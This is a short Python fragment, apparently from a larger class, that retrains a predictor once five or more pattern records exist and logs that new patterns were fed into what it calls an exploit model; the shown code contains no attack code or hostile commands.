                # Retrain the model with new data
                if len(self.predictor.pattern_db.records) >= 5:
                    self.predictor.train_model(epochs=50)
                self._log(f'  Fed {len(self.discoveries)} new patterns into exploit model', '93')
